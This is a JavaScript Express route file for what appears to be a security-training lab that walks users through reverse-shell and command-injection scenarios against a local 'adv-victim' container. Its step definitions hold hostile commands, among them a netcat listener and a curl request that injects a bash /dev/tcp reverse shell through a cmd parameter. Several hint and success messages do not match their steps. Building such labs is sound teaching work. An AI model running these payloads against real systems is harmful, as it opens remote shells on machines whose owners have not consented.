const express = require('express');
const router = express.Router();
const { spawn } = require('child_process');
const AdvancedAttack = require('../models/AdvancedAttack');
const AttackLog = require('../models/AttackLog');

// Attack scenario configurations
const attackScenarios = {
  reverse_shell: {
    title: "Reverse Shell Attack",
    description: "Learn to establish a reverse shell connection to gain remote access.",
    steps: [
      {
        order: 1,
        title: "Reconnaissance",
        description: "First, let's check if our target is accessible. Try pinging the adv-victim container with 4 pings.",
        hint: "Use the ping command with -c 4 flag and the container name(adv-victim)",
        expectedCommand: "ping -c 4 adv-victim",
        validation: "contains",
        successMessage: "Great! The target is reachable. This confirms our network connectivity.",
        failureMessage: "Make sure you're using the ping command with -c 4 flag and the container name 'adv-victim'"
      },
      {
        order: 2,
        title: "Port Scanning",
        description: "Now, let's find open ports on the target. We'll use nmap for this.",
        hint: "Use nmap with basic TCP scan",
        expectedCommand: "nmap adv-victim",
        validation: "contains",
        successMessage: "Excellent! You've discovered port 80 is open. We can use this web server to deliver our payload.",
        failureMessage: "Try running a basic nmap scan on the target"
      },
      {
        order: 3,
        title: "Setting up Listener",
        description: "Let's set up a netcat listener on our attacking machine on port 4444 to receive the reverse shell connection. After running this command, click 'Execute' again to proceed to the next step while keeping the listener running.",
        hint: "Use nc -lvnp with port 4444",
        expectedCommand: "nc -lvnp 4444",
        validation: "startsWith",
        autoProgress: true,
        successMessage: "Perfect! Your listener is now waiting for incoming connections on port 4444. Click 'Execute' again to proceed to step 4 while keeping this terminal open!",
        failureMessage: "The netcat listener should be set up on port 4444"
      },
      {
        order: 4,
        title: "Payload Delivery (New Terminal)",
        description: "IMPORTANT: Keep your netcat listener running! In a new terminal window, execute this curl command to send the reverse shell payload.",
        hint: "Use curl with the exact payload format provided",
        expectedCommand: "curl \"http://adv-victim/exec.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/attacker/4444+0>%261'\"",
        validation: "contains",
        successMessage: "Excellent! The payload has been delivered. Switch back to your netcat listener terminal - you should see the incoming connection!",
        failureMessage: "Make sure you're using the exact curl command format with the correct URL encoding"
      }
    ]
  },
  command_injection: {
    title: "Command Injection Attack",
    description: "Learn to exploit command injection vulnerabilities in web applications.",
    steps: [
      {
        order: 1,
        title: "Initial Testing",
        description: "Let's test for basic command injection using simple commands.",
        hint: "Try using semicolon (;) with a basic command",
        expectedCommand: "curl http://adv-victim/exec.php?cmd=ls",
        validation: "contains",
        successMessage: "Good start! The application appears vulnerable to command injection.",
        failureMessage: "Make sure to use the semicolon before your command"
      },
      {
        order: 2,
        title: "System Information",
        description: "Let's gather system information using command injection.",
        hint: "Try to view system information files",
        expectedCommand: "curl http://adv-victim/exec.php?cmd=whoami;id",
        validation: "contains",
        successMessage: "Excellent! You've accessed sensitive system information.",
        failureMessage: "Try accessing common system files for information gathering"
      },
      

      {
        order: 3,
        title: "Advanced Injection",
        description: "Now, let's try more complex command injection using pipes and redirections.",
        hint: "Use command chaining with pipes",
        expectedCommand: "curl http://adv-victim/exec.php?cmd=touch hacked.txt",
        validation: "contains",
        successMessage: "Great work! You've found SUID binaries that could be useful for privilege escalation.",
        failureMessage: "Try using the find command to search for SUID binaries"
      }
    ]
  }
};

// Start a new advanced attack session(this one)
router.post('/start', async (req, res) => {
  try {
    const { userId, attackType } = req.body;
    console.log("Hey From start", attackType)
    if (!attackScenarios[attackType]) {
      return res.status(400).json({ error: 'Invalid attack type' });
    }
    const io = req.app.get('io');

    
    const scenario = attackScenarios[attackType];
    
    const attack = new AdvancedAttack({
      userId,
      attackType,
      steps: scenario.steps,
      currentStep: 0
    });

    await attack.save();
    // Broadcast attack start to all clients
    io.emit('attackStart', { 
      attackId: attack._id,
      userId,
      attackType,
      timestamp: new Date(),
      status: 'running'
    });

    res.json({
      attackId: attack._id,
      title: scenario.title,
      description: scenario.description,
      currentStep: attack.currentStep,
      steps: scenario.steps
    });
  } catch (error) {
    console.error('Error starting advanced attack:', error);
    res.status(500).json({ error: 'Failed to start attack' });
  }
});

// Execute command and validate step (not there)
router.post('/execute', async (req, res) => {
  try {
    const { attackId, command } = req.body;
    const attack = await AdvancedAttack.findById(attackId);
    
    if (!attack) {
      return res.status(404).json({ error: 'Attack session not found' });
    }

    const currentStep = attack.steps[attack.currentStep];
    const io = req.app.get('io');

    // Special handling for continuous commands
    const isLongRunningCommand = command.startsWith('ping') && !command.includes('-c');
    const modifiedCommand = isLongRunningCommand ? `${command} -c 4` : command;

    // Execute command in attacker container
    const dockerExec = spawn('docker', ['exec', 'attacker', 'bash', '-c', modifiedCommand]);
    
    let output = '';
    
    dockerExec.stdout.on('data', (data) => {
      const chunk = data.toString();
      output += chunk;
      io.emit('terminalOutput', { attackId, output: chunk });
    });

    dockerExec.stderr.on('data', (data) => {
      const chunk = data.toString();
      output += chunk;
      io.emit('terminalOutput', { attackId, output: chunk });
    });

    dockerExec.on('close', async (code) => {
      // Save command output
      attack.terminalOutput.push({
        step: attack.currentStep,
        command,
        output
      });

      // Validate command
      const isValid = validateCommand(command, currentStep.expectedCommand, currentStep.validation);
      
      if (isValid) {
        currentStep.completed = true;
        attack.score += 10;
        
        // Move to next step if available
        if (attack.currentStep < attack.steps.length - 1) {
          console.log(attack.currentStep)
          attack.currentStep += 1;
        } else {
          attack.status = 'completed';
          attack.completionTime = new Date();
        }
      }

      await attack.save();

      res.json({
        success: isValid,
        message: isValid ? currentStep.successMessage : currentStep.failureMessage,
        output,
        nextStep: isValid ? attack.steps[attack.currentStep] : null,
        completed: attack.status === 'completed',
        score: attack.score
      });
    });
  } catch (error) {
    console.error('Error executing command:', error);
    res.status(500).json({ error: 'Failed to execute command' });
  }
});

// Get hint for current step
router.post('/hint', async (req, res) => {
  console.log("Hey")
  try {
    const { attackId } = req.body;
    const attack = await AdvancedAttack.findById(attackId);
    
    if (!attack) {
      return res.status(404).json({ error: 'Attack session not found' });
    }

    if (attack.hints.available <= 0) {
      return res.status(400).json({ error: 'No hints available' });
    }

    const currentStep = attack.steps[attack.currentStep];
    attack.hints.used += 1;
    attack.hints.available -= 1;
    attack.score = Math.max(0, attack.score - 5); // Penalty for using hint
    
    await attack.save();

    res.json({
      hint: currentStep.hint,
      hintsAvailable: attack.hints.available,
      score: attack.score
    });
  } catch (error) {
    console.error('Error getting hint:', error);
    res.status(500).json({ error: 'Failed to get hint' });
  }
});

// Get attack status and progress
router.get('/status/:attackId', async (req, res) => {
  try {
    const attack = await AdvancedAttack.findById(req.params.attackId);
    
    if (!attack) {
      return res.status(404).json({ error: 'Attack session not found' });
    }

    const scenario = attackScenarios[attack.attackType];

    res.json({
      title: scenario.title,
      description: scenario.description,
      currentStep: attack.currentStep,
      step: attack.steps[attack.currentStep],
      status: attack.status,
      score: attack.score,
      hints: attack.hints,
      terminalOutput: attack.terminalOutput
    });
  } catch (error) {
    console.error('Error getting attack status:', error);
    res.status(500).json({ error: 'Failed to get attack status' });
  }
});

// Get attack steps
router.get('/:attackType/steps', (req, res) => {
    const { attackType } = req.params;
    const scenario = attackScenarios[attackType];
    
    if (!scenario) {
        return res.status(404).json({ error: 'Attack scenario not found' });
    }
    
    res.json(scenario.steps);
});

// Track progress(this one)
router.post('/progress', async (req, res) => {
    const { userId, attackType, stepNumber } = req.body;
    
    try {
        let attack = await AdvancedAttack.findOne({ userId, attackType });
        
        if (!attack) {
            attack = new AdvancedAttack({
                userId,
                attackType,
                currentStep: stepNumber,
                completed: false
            });
        } else {
            attack.currentStep = stepNumber;
            if (stepNumber > attack.currentStep) {
                attack.currentStep = stepNumber;
            }
        }
        
        // If this is the last step, mark as completed and log
        const scenario = attackScenarios[attackType];
        if (scenario && stepNumber >= scenario.steps.length) {
            attack.status = 'completed';
            attack.completionTime = new Date();
            await AttackLog.create({
                userId: attack.userId,
                attackType: attack.attackType,
                targetUrl: 'adv-victim',
                command: 'advanced_attack_complete',
                output: 'All steps completed',
                status: 'completed',
                timestamp: new Date()
            });
        }
        
        await attack.save();
        res.json({ success: true });
    } catch (error) {
        console.error('Error updating progress:', error);
        res.status(500).json({ error: 'Failed to update progress' });
    }
});

// Helper function to validate commands
function validateCommand(input, expected, validationType) {
  switch (validationType) {
    case 'exact':
      return input.trim() === expected.trim();
    case 'contains':
      // For ping commands, ensure they use -c flag
      if (expected.includes('ping')) {
        const hasCount = input.includes('-c') || input.includes('-n');
        return input.includes('adv-victim') && hasCount;
      }
      return input.includes(expected);
    case 'regex':
      return new RegExp(expected).test(input);
    default:
      return false;
  }
}

module.exports = router; 